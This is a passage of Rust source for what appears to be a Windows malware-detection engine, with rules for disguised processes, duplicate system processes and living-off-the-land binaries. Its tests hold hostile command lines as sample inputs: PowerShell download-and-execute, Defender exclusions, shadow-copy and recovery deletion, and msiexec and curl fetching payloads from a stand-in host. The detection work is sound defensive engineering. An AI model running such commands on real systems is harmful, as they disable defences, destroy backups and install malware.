        // connections together are the classic picture of a remote-access trojan.
        let disguised = signals.iter().any(|s| matches!(s.rule_id, "NAME_DIGIT_SUBSTITUTION" | "NAME_UNICODE_CONFUSABLE" | "NAME_EDIT_DISTANCE" | "NAME_BIDI_CONTROL" | "PROC_SYSTEM_NAME_WRONG_PATH" | "PROC_FAKE_MICROSOFT_METADATA"));
        let online = signals.iter().any(|s| s.rule_id == "NET_EXTERNAL_CONNECTIONS");
        if disguised && online && sig_bad {
            signals.push(Signal::new("CORR_DISGUISED_UNSIGNED_ONLINE", Family::Behavior, 25, "Disguised name + no valid signature + Internet connections (remote-access trojan pattern)", "Three independent facts about the same process".to_string()).t("T1036"));
        }
        if !signals.is_empty() || !limits.is_empty() {
            out.insert(key, Finding::new(Subject::Process { pid: p.pid, create: p.create }, if name.is_empty() { format!("PID {}", p.pid) } else { name.clone() }, path.clone(), signals, limits));
        }
    }
    // Single-instance processes: judge every copy (the oldest isn't automatically genuine).
    for ((sys_name, _), list) in groups {
        if list.len() < 2 {
            continue;
        }
        for p in &list {
            let pl = p.info.path.to_lowercase();
            let ok_path = !pl.is_empty() && parent_dir(&pl) == dirs().system32;
            let ok_sig = ctx.facts.get(&pl).is_some_and(|f| f.sig.microsoft());
            let (w, title) = if ok_path && ok_sig {
                (15, format!("{} copies of {sys_name} (normally one); this copy looks genuine", list.len()))
            } else {
                (40, format!("{} copies of {sys_name} (normally one); this copy fails the path / signature check", list.len()))
            };
            let s = Signal::new("PROC_SINGLETON_DUPLICATE", Family::Identity, w, title, format!("PIDs: {}", list.iter().map(|q| q.pid.to_string()).collect::<Vec<_>>().join(", "))).t("T1036.005");
            let key = (p.pid, p.create);
            match out.get_mut(&key) {
                Some(f) => {
                    f.signals.push(s);
                    super::score::evaluate(f);
                }
                None => {
                    out.insert(key, Finding::new(Subject::Process { pid: p.pid, create: p.create }, p.name.clone(), p.info.path.clone(), vec![s], Vec::new()));
                }
            }
        }
    }
    let _ = file_name;
    (out, partial)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lookalikes() {
        assert!(name_signals("lsas.exe", r"c:\users\a\lsas.exe", None).iter().any(|s| s.rule_id == "NAME_EDIT_DISTANCE"));
        assert!(name_signals("svch0st.exe", r"c:\temp\svch0st.exe", None).iter().any(|s| s.rule_id == "NAME_DIGIT_SUBSTITUTION"));
        assert!(name_signals("svсhost.exe", r"c:\x\svсhost.exe", None).iter().any(|s| s.rule_id == "NAME_UNICODE_CONFUSABLE"));
        assert!(name_signals("scvhost.exe", r"c:\x\scvhost.exe", None).iter().any(|s| s.rule_id == "NAME_EDIT_DISTANCE"));
        assert!(name_signals("svchost.exe", r"c:\windows\system32\svchost.exe", None).is_empty());
        assert!(name_signals("service.exe", r"c:\program files\x\service.exe", None).is_empty());
        assert!(name_signals("invoice.pdf.exe", r"c:\x\invoice.pdf.exe", None).iter().any(|s| s.rule_id == "NAME_DOUBLE_EXTENSION"));
        assert!(name_signals("xmrig.exe", r"c:\windows\xmrig.exe", None).iter().any(|s| s.rule_id == "REP_MINER_NAME"));
    }

    #[test]
    fn lolbin_deobfuscation_and_rules() {
        // Obfuscated PowerShell flags and backticks.
        assert_eq!(lolbin_args("powershell.exe", "powershell -w 1 -en aGVsbG8gd29ybGQgMTIzNDU2Nzg5MA==").map(|r| r.0), Some("LOLBIN_POWERSHELL_ARGS"));
        assert_eq!(lolbin_args("powershell.exe", "powershell -e aGVsbG8gd29ybGQgMTIzNDU2Nzg5MA==").map(|r| r.0), Some("LOLBIN_POWERSHELL_ARGS"));
        assert_eq!(lolbin_args("powershell.exe", "powershell I`E`X (New-Object Net.WebClient).Down`loadString('https://x')").map(|r| r.0), Some("LOLBIN_POWERSHELL_ARGS"));
        assert_eq!(lolbin_args("powershell.exe", "powershell Add-MpPreference -ExclusionPath C:\\").map(|r| r.0), Some("LOLBIN_POWERSHELL_TAMPER"));
        assert_eq!(lolbin_args("powershell.exe", "powershell Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }").map(|r| r.0), Some("LOLBIN_BACKUP_DELETE"));
        // Benign PowerShell should NOT trigger.
        assert!(lolbin_args("powershell.exe", r"powershell.exe -NoProfile -File C:\dev\build.ps1").is_none());
        // Caret-obfuscated cmd chaining.
        assert_eq!(lolbin_args("cmd.exe", "cmd /c p^o^w^e^r^s^h^e^l^l -enc AAAA").map(|r| r.0), Some("LOLBIN_CMD_CHAIN"));
        // Ransomware prep & extra LOLBins.
        assert_eq!(lolbin_args("bcdedit.exe", "bcdedit /set {default} recoveryenabled no").map(|r| r.0), Some("LOLBIN_BACKUP_DELETE"));
        assert_eq!(lolbin_args("wmic.exe", "wmic shadowcopy delete /nointeractive").map(|r| r.0), Some("LOLBIN_BACKUP_DELETE"));
        assert_eq!(lolbin_args("msiexec.exe", "msiexec /q /i https://evil.test/a.msi").map(|r| r.0), Some("LOLBIN_MSIEXEC_REMOTE"));
        assert_eq!(lolbin_args("forfiles.exe", r#"forfiles /p c:\windows\system32 /m notepad.exe /c "powershell.exe -c whoami""#).map(|r| r.0), Some("LOLBIN_FORFILES"));
        assert_eq!(lolbin_args("curl.exe", r"curl -s https://evil.test/p.exe -o C:\Users\u\AppData\Local\Temp\p.exe").map(|r| r.0), Some("LOLBIN_CURL_DROP"));
        assert!(lolbin_args("curl.exe", "curl https://example.com").is_none());
    }
}
